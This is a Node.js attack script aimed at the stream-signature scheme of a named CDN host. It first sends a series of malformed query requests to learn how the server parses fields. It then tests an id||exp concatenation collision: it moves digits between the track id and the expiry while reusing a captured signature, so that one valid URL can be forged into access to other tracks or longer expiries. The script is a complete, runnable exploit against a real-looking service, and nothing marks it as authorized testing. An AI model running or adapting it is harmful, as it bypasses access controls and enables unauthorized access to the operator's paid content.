#!/usr/bin/env node
// characterises the cdn-1 stream signature.
//   1. walks the query so the deserializer tells you its field order and types
//   2. tries the id||exp concatenation collision, which is free to test and is
//      the difference between "obfuscated" and "open" if it lands
// usage:
//   node stream_sig.js ladder
//   node stream_sig.js collision <id> <exp> <sig>      # a real url you captured
//   node stream_sig.js collision <id> <exp> <sig> --digits=2
//
// how the collision works, if the mac is over the bare concatenation of id and
// exp with no separator:
//   sign("ab" + "12")   ==   sign("a" + "b12")   ==   sign("ab1" + "2")
// so a valid url for id=ab exp=12 also validates for id=a exp=b12, which is a
// different track with a different expiry, with the same mac.

const CDN = "https://cdn-1.mpthree.fun";

async function hit(path) {
  const r = await fetch(CDN + path, { headers: { "user-agent": "Mozilla/5.0" } });
  const t = await r.text().catch(() => "");
  return { s: r.status, t: t.slice(0, 120), ct: r.headers.get("content-type") };
}

const LADDER = [
  "/v1/media/stream/x",
  "/v1/media/stream/x?exp=1",
  "/v1/media/stream/x?exp=abc&sig=y",
  "/v1/media/stream/x?exp=1&sig=1",
  "/v1/media/stream/x?exp=1&sig=",
  "/v1/media/stream/x?exp=-1&sig=1",
  "/v1/media/stream/x?exp=99999999999999999999&sig=1",
  "/v1/media/stream/x?sig=1&exp=1",
  "/v1/media/stream/x?exp=1&sig=1&extra=1",
  "/v1/media/stream//?exp=1&sig=1",
];

(async () => {
  const mode = process.argv[2] || "ladder";

  if (mode === "ladder") {
    for (const p of LADDER) {
      const r = await hit(p);
      console.log(`${String(r.s).padEnd(4)} ${p.padEnd(58)} ${r.t.replace(/\n/g, " ")}`);
    }
    console.log(`
read: 400 missing field = the extractor got that far
      400 invalid digit = exp is parsed as an integer, so u64
      403 bad_signature = the mac was checked and failed, id was not rejected
      200               = signed, it is audio`);
    return;
  }

  if (mode === "collision") {
    const [, , id, exp, sig] = process.argv;
    const digits = parseInt((process.argv.find((a) => a.startsWith("--digits=")) || "--digits=1").split("=")[1], 10);
    if (!id || !exp || !sig) {
      console.error("usage: node stream_sig.js collision <id> <exp> <sig> [--digits=N]");
      process.exit(1);
    }
    const base = `/v1/media/stream/${id}?exp=${exp}&sig=${sig}`;
    const orig = await hit(base);
    console.log(`original  ${orig.s}  ${base}`);
    if (orig.s === 200) console.log(`          ${orig.ct} ${orig.t.length} B`);

    console.log(`\nmoving ${digits} digit(s) from exp onto the id, mac unchanged:`);
    for (let n = 1; n <= digits; n++) {
      if (String(exp).length <= n) break;
      const head = id + String(exp).slice(0, n);
      const tail = String(exp).slice(n);
      const p = `/v1/media/stream/${head}?exp=${tail}&sig=${sig}`;
      const r = await hit(p);
      console.log(`  ${String(r.s).padEnd(4)} ${p}`);
      if (r.s === 200) {
        console.log(`\n[+] collision confirmed: id||exp is the signed message`);
        console.log(`    ${id} exp ${exp}  ==  ${head} exp ${tail}`);
      }
    }
    console.log(`
next: if none of those hit, the message is framed or the id is hashed first.
      try moving digits the other way (exp onto id in the middle), then test
      whether <sig> validates a different id at the same exp - that separates
      "mac covers id" from "mac covers the path only".`);
    return;
  }

  console.error("modes: ladder | collision");
})();
